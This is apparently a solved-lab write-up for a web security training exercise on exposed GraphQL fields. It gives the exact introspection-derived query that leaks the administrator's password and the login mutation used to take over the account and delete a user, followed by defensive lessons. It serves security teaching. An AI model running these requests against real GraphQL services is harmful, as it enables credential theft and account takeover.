# Lab: Accidental exposure of private GraphQL fields

- **Lab Name:** Accidental exposure of private GraphQL fields
- **Vulnerability Type:** GraphQL API — sensitive data exposure through introspection / over-permissive schema
- **Difficulty:** Apprentice
- **Status:** SOLVED 28 Nov 2026 (banner verified)
- **Instance:** https://0a9600860447777a807cb7db0071005d.web-security-academy.net/
- **Endpoint:** `POST /graphql/v1`

## Solution

1. Login on this lab is a GraphQL mutation (the login form calls
   `gqlLogin()`, which sends `mutation login($input: LoginInput!)`).
2. Introspection (aliased `__type` queries) shows a `getUser(id: Int!)` query
   and the `User` type fields: `id, username, password` — the password field
   is exposed in the schema.
3. Query the administrator (id `1`) directly:

   ```json
   POST /graphql/v1
   {"query": "query{getUser(id:1){id username password}}"}
   ```

   Response:

   ```json
   {"data": {"getUser": {"id": 1, "username": "administrator",
   "password": "zxb523nwnd83s390g4q5"}}}
   ```

4. Log in as the administrator with the GraphQL login mutation
   (`mutation login($input: LoginInput!) { login(input: $input) { token success } }`,
   variables `{input:{username:"administrator", password:"zxb523nwnd83s390g4q5"}}`),
   set the returned token as the `session` cookie, open `/admin` and delete
   `carlos` (`GET /admin/delete?username=carlos`).
   "Congratulations, you solved the lab!" banner verified.

## Practical Explanation

The `User` type returned the password hash/plaintext as a regular field, and
`getUser` accepted any ID with no access check — a classic IDOR combined with
schema over-exposure. Introspection told the attacker exactly which query to
call and which fields to ask for. Once the admin password was known, the rest
was a normal login + admin-panel delete.

## Lessons Learned

- Never put password (or other secret) fields on a GraphQL type that clients
  can query — even if the front end never requests them, introspection (or
  guessing) exposes them.
- Object lookups by ID (`getUser(id: …)`) need an authorization check, not
  just authentication.
- The login mutation returns a token that becomes the `session` cookie — set
  exactly one host cookie (see Lab 4 notes: duplicate session cookies break
  the lab's solved-state check).
